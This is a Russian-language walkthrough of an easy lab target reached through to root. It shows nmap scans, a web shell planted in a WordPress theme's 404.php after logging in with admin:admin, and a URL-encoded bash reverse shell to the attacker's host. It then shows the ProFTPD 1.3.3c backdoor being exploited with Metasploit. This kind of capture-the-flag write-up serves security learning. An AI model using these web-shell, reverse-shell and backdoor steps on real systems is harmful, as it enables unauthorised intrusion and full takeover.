Цель: получить права доступа пользователя root(сложность: Easy)

Решение:
1. Ищем IP жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
Вывод: 10.0.2.7

2. Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -v -p- 10.0.2.7 -oN csec_nmap_scan
```
Вывод:
```
  # Nmap 7.99 scan initiated Fri Jul 24 10:43:56 2026 as: /usr/lib/nmap/nmap --privileged -sS -sC -sV -v -p- -oN csec_nmap 10.0.2.7
Nmap scan report for 10.0.2.7
Host is up (0.00020s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD 1.3.3c
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d6:01:90:39:2d:8f:46:fb:03:86:73:b3:3c:54:7e:54 (RSA)
|   256 f1:f3:c0:dd:ba:a4:85:f7:13:9a:da:3a:bb:4d:93:04 (ECDSA)
|_  256 12:e2:98:d2:a3:e7:36:4f:be:6b:ce:36:6b:7e:0d:9e (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html).
MAC Address: 08:00:27:F5:D3:63 (Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Jul 24 10:44:16 2026 -- 1 IP address (1 host up) scanned in 20.03 seconds
```

3. (Если честно в начале я пошёл смотреть 80й порт, добавил в /etc/hosts 10.0.2.7 vtcsec, с помощью gobuster и feroxbuster нашёл директорию \secret(там ещё тоже много чего файловых папок каких то но это phpшки которые не смотрительны), просканировал на скрытые папки этот \secret и увидел wp-login где зарегистрировался с помощью admin:admin, нашёл вкладку Plugin -> Editor -> 404.php, в этот код вставил шелл для того, чтобы можно было через поисковую строку выполнять команды cmd и, включив на атакующей м. nc -lvnp 4444 и после этого включив через поисковую строку: http://vtcsec/secret/wp-content/themes/twentyseventeen/404.php?cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.0.2.15%2F4444%200%3E%261%22 => получаем шелл-терминал пользователя www-data на своей атакующей машине. Далее сканировал пооооолностью эту жертву через этот терминал, итог - абсолютно ничего, как минимум я не нашёл ничего где можно зацепиться. Короче потратил на это 2 дня. Решил выбрать другой вектор)

4. Попробовал использовать автоматический сканер уязвимостей подряд по портам - сначала ftp:
```bash
  nmap --script vuln -p 21 10.0.2.7
```
Вывод: 
```
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-28 08:18 -0400
  Stats: 0:00:10 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
  NSE Timing: About 84.47% done; ETC: 08:19 (0:00:00 remaining)
  Nmap scan report for vtcsec (10.0.2.7)
  Host is up (0.00077s latency).

  PORT   STATE SERVICE
  21/tcp open  ftp
  | ftp-proftpd-backdoor: 
  |   This installation has been backdoored.
  |   Command: id
  |_  Results: uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
  MAC Address: 08:00:27:F5:D3:63 (Oracle VirtualBox virtual NIC)

  Nmap done: 1 IP address (1 host up) scanned in 17.31 seconds
```

5. Это уже зацепка! Теперь через msfconsole используем уязвимости для найденного бэкдора:
```bash
  msf > use exploit/unix/ftp/proftpd_133c_backdoor 
  msf exploit(unix/ftp/proftpd_133c_backdoor) > show options

  Module options (exploit/unix/ftp/proftpd_133c_backdoor):

     Name    Current Setting  Required  Description
     ----    ---------------  --------  -----------
     RHOSTS                   yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
     RPORT   21               yes       The target port (TCP)


    Exploit target:

    Id  Name
     --  ----
     0   Automatic



  View the full module info with the info, or info -d command.

  msf exploit(unix/ftp/proftpd_133c_backdoor) > set RHOSTS 10.0.2.7
  RHOSTS => 10.0.2.7
  msf exploit(unix/ftp/proftpd_133c_backdoor) > set RPORT 21
  RPORT => 21
  msf exploit(unix/ftp/proftpd_133c_backdoor) > set LHOST 10.0.2.15
  LHOST => 10.0.2.15
  msf exploit(unix/ftp/proftpd_133c_backdoor) > set LPORT 4444
  LPORT => 4444
  msf exploit(unix/ftp/proftpd_133c_backdoor) > show payloads

  Compatible Payloads
  ===================

     #  Name                                        Disclosure Date  Rank    Check  Description
     -  ----                                        ---------------  ----    -----  -----------
     0  payload/cmd/unix/adduser                    .                normal  No     Add user with useradd
     1  payload/cmd/unix/bind_perl                  .                normal  No     Unix Command Shell, Bind TCP (via Perl)
     2  payload/cmd/unix/bind_perl_ipv6             .                normal  No     Unix Command Shell, Bind TCP (via perl) IPv6
     3  payload/cmd/unix/generic                    .                normal  No     Unix Command, Generic Command Execution
     4  payload/cmd/unix/reverse                    .                normal  No     Unix Command Shell, Double Reverse TCP (telnet)
     5  payload/cmd/unix/reverse_bash_telnet_ssl    .                normal  No     Unix Command Shell, Reverse TCP SSL (telnet)
     6  payload/cmd/unix/reverse_perl               .                normal  No     Unix Command Shell, Reverse TCP (via Perl)
     7  payload/cmd/unix/reverse_perl_ssl           .                normal  No     Unix Command Shell, Reverse TCP SSL (via perl)
     8  payload/cmd/unix/reverse_ssl_double_telnet  .                normal  No     Unix Command Shell, Double Reverse TCP SSL (telnet)

  msf exploit(unix/ftp/proftpd_133c_backdoor) > set payload cmd/unix/bind_perl
  payload => cmd/unix/bind_perl
  msf exploit(unix/ftp/proftpd_133c_backdoor) > exploit
  [*] 10.0.2.7:21 - Sending Backdoor Command
  [*] Started bind TCP handler against 10.0.2.7:4444
  [*] Command shell session 1 opened (10.0.2.15:33131 -> 10.0.2.7:4444) at 2026-07-28 08:39:15 -0400
```
6. Итоговый результат:
```bash
  id
  uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
  whoami
  root
  sudo -l
  Matching Defaults entries for root on vtcsec:
      env_reset, mail_badpass,
      secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

  User root may run the following commands on vtcsec:
      (ALL : ALL) ALL
```
